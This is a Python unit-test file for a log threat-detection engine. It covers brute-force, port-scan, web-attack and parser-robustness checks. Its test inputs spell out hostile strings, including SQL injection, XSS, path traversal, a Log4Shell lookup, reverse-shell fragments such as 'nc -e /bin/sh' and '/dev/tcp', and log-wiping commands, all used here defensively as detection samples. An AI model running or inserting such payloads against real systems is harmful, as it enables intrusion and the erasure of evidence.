import sys
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent / "src" / "engines"))
import detection  # noqa: E402
from detection import LogParser, ThreatAnalyzer  # noqa: E402

NORMAL = [
    "Apr  6 09:00:02 web1 dbus-daemon[700]: [system] Successfully activated service 'org.freedesktop.hostname1'",
    "Apr  6 09:00:03 web1 systemd[1]: Couldn't find user's preferences, using defaults",
    "Apr  6 09:00:05 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update",
    "Apr  6 09:00:06 web1 sshd[811]: Accepted publickey for alice from 10.1.1.5 port 51111 ssh2",
    "Apr  6 09:00:07 web1 sshd[812]: Failed password for alice from 10.1.1.5 port 51112 ssh2",
    "Apr  6 09:01:01 web1 CRON[90]: (root) CMD (cd /opt/app && curl https://example.com/health; id)",
    "Apr  6 09:01:02 web1 app[91]: registered callback for upload of user data",
    '10.1.1.5 - - [06/Apr/2026:10:00:00 +0000] "GET /shop;id=5?q=o\'brien HTTP/1.1" 200 12 "-" "Mozilla/5.0"',
]


def scan(lines, **kwargs):
    analyzer = ThreatAnalyzer(**kwargs)
    for line in lines:
        analyzer.process(LogParser.parse(line))
    return analyzer


def types(analyzer):
    return {t["type"] for t in analyzer.threats}


def failures(count, stamp="Apr  6 10:{m:02d}:{s:02d}", step=1, ip="45.9.148.3"):
    return [stamp.format(m=i * step // 60, s=i * step % 60) +
            f" web1 sshd[9]: Failed password for invalid user bob from {ip} port 4 ssh2" for i in range(count)]


class DetectionTest(unittest.TestCase):
    def test_normal_logs_stay_low(self):
        s = scan(NORMAL).summary()
        self.assertEqual(s["level"], "LOW", s)

    def test_brute_force_in_every_timestamp_style(self):
        for stamp in ("Apr  6 10:{m:02d}:{s:02d}", "2026-04-06T10:{m:02d}:{s:02d}.123456+00:00",
                      "<34>1 2026-04-06T10:{m:02d}:{s:02d}Z"):
            lines = failures(5, stamp)
            if stamp.startswith("<34>1"):
                lines = [x.replace("sshd[9]:", "sshd 9 - -") for x in lines]
            a = scan(lines)
            self.assertIn("BRUTE_FORCE", types(a), stamp)
            self.assertEqual(a.summary()["level"], "CRITICAL")

    def test_brute_force_limits(self):
        self.assertNotIn("BRUTE_FORCE", types(scan(failures(4))))
        self.assertNotIn("BRUTE_FORCE", types(scan(failures(8, step=400))))  # one try every 6m40s
        one = [t for t in scan(failures(50)).threats if t["type"] == "BRUTE_FORCE"]
        self.assertEqual(len(one), 1)  # one alert, not 46

    def test_repeated_message_counts_every_attempt(self):
        line = "Apr  6 10:00:00 web1 sshd[9]: message repeated 5 times: [ Failed password for root from 45.9.148.3 port 4 ssh2]"
        self.assertIn("BRUTE_FORCE", types(scan([line])))

    def test_login_after_brute_force_is_a_compromise(self):
        ok = "Apr  6 10:01:00 web1 sshd[9]: Accepted password for root from {} port 5 ssh2"
        self.assertIn("ACCOUNT_COMPROMISED", types(scan(failures(6) + [ok.format("45.9.148.3")])))
        self.assertNotIn("ACCOUNT_COMPROMISED", types(scan(failures(6) + [ok.format("10.1.1.5")])))

    def test_port_scan(self):
        lines = [f"Apr  6 10:00:{i:02d} fw kernel: DROP SRC=45.9.148.3 DST=10.0.0.2 PROTO=TCP SPT=4 DPT={i + 1}" for i in range(15)]
        self.assertIn("PORT_SCAN", types(scan(lines)))
        self.assertNotIn("PORT_SCAN", types(scan(lines[:14])))

    def test_web_attacks(self):
        def web(request, status=200):
            return f'45.9.148.3 - - [06/Apr/2026:10:00:00 +0000] "GET {request} HTTP/1.1" {status} 1 "-" "Mozilla/5.0"'
        for request, kind in [("/?id=1%20UNION%20SELECT%20*%20FROM%20users", "SQL_INJECTION"),
                              ("/?id=1'+OR+'1'='1", "SQL_INJECTION"), ("/?q=%3Cscript%3Ealert(1)", "XSS"),
                              ("/%252e%252e%252f%252e%252e%252fetc/passwd", "PATH_TRAVERSAL"),
                              ("/?h=;cat%20/etc/passwd", "COMMAND_INJECTION"), ("/${jndi:ldap://x/a}", "LOG4SHELL")]:
            a = scan([web(request)])
            self.assertIn(kind, types(a), request)
            self.assertEqual(a.threats[0]["source_ip"], "45.9.148.3")
        self.assertIn("WEB_PROBING", types(scan([web(f"/x{i}", 404) for i in range(20)])))

    def test_json_and_unknown_formats(self):
        self.assertIn("SSH_FAILED", types(scan(['{"time":"2026-04-06T10:00:00Z","msg":"Failed password for root from 45.9.148.3"}'])))
        a = scan(["something odd UNION SELECT password"])
        self.assertEqual((a.summary()["unknown_format"], types(a)), (1, {"SQL_INJECTION"}))
        for bad in ("{broken", "[]", "{}", "\x00\xff", "Feb 30 99:99:99 h p: x"):
            scan([bad])  # must not raise
        self.assertIsNone(LogParser.parse("  \n"))

    def test_watchlist(self):
        self.assertIn("WATCHLIST_IP", types(scan(NORMAL, watchlist={"10.1.1.5": {"severity": "critical"}})))

    def test_hostile_lines_are_not_slow(self):
        for part in ("<a ", "nc ", "SRC=1 ", "' OR '", "; "):
            start = time.perf_counter()
            scan(["Apr  6 10:00:00 w a: " + part * 100_000])
            self.assertLess(time.perf_counter() - start, 1, part)

    def test_memory_is_bounded(self):
        a = ThreatAnalyzer(live=True)
        a.MAX_TRACKED = 50
        for i in range(500):
            a.process(LogParser.parse(failures(1, ip=f"9.9.{i // 250}.{i % 250}")[0]))
        self.assertLessEqual(len(a._seen["fail"]), 50)
        self.assertEqual(a.threats, [])


class SpeedTest(unittest.TestCase):
    """The quick checks that skip slow patterns must never hide an attack."""

    def test_every_way_to_match_a_pattern_passes_the_quick_check(self):
        samples = {
            "SSH_FAILED": ["Failed password for root from 1.2.3.4"],
            "SQL_INJECTION": ["UNION ALL SELECT", "' or '1'='1", "or 5 = 5", "; drop  table x", "xp_cmdshell", "SLEEP(5", "Benchmark(9", "UNION \u017fELECT"],
            "XSS": ["<SCRIPT>", "JavaScript:", "<img src=x onerror="],
            "PATH_TRAVERSAL": ["../../", "..\\..\\", "../etc/", "..\\windows\\"],
            "LOG4SHELL": ["${JNDI:"],
            "COMMAND_INJECTION": ["; cat /etc/x", "|whoami", "&& ID;", "$(wget http", "`curl http"],
            "REVERSE_SHELL": ["nc 1.2.3.4 -e /bin/sh", "bash -i", "/dev/tcp/1", "reverse_shell"],
            "C2_TRAFFIC": ["C2 beacon", "Cobalt Strike"],
            "DATA_EXFILTRATION": ["Exfil"],
            "LOG_TAMPERING": ["rm -rf /var/log", "history -c"],
            "SETUID_CHANGE": ["chmod u+s", "chmod 4755"],
            "SCANNER_TOOL": ["sqlmap", "nikto", "masscan", "nmap", "gobuster", "dirbuster", "port scan"],
            "KERNEL_PANIC": ["kernel panic", "\u212aernel panic"],
        }
        self.assertEqual(samples.keys(), detection.PATTERNS.keys())
        self.assertEqual(detection.WORDS.keys(), detection.PATTERNS.keys())
        for name, texts in samples.items():
            for text in texts:
                for form in (text, text.upper(), text.lower()):
                    if detection.PATTERNS[name][0].search(form):
                        self.assertTrue(detection._may_match(detection.WORDS[name], form), (name, form))
                self.assertTrue(detection.PATTERNS[name][0].search(text), (name, text))

    def test_times_are_read_the_same_with_and_without_the_shortcut(self):
        for text in ("Apr  6 10:00:05", "06/Apr/2026:10:00:05 +0530", "2026-04-06T10:00:05Z", "2026-04-06 10:00:05,1234567+02:00",
                     "2026-04-06T10:00:05.5", "2026-04-06T24:00:05Z", "2026-04-06T10:00:60Z", "Apr 31 10:00:05", "-", "10:00:05"):
            slow, quick = detection._read_time(text), detection._epoch(text)
            self.assertEqual(slow is None, quick is None, text)
            self.assertAlmostEqual(slow or 0, quick or 0, 5, text)


if __name__ == "__main__":
    unittest.main()
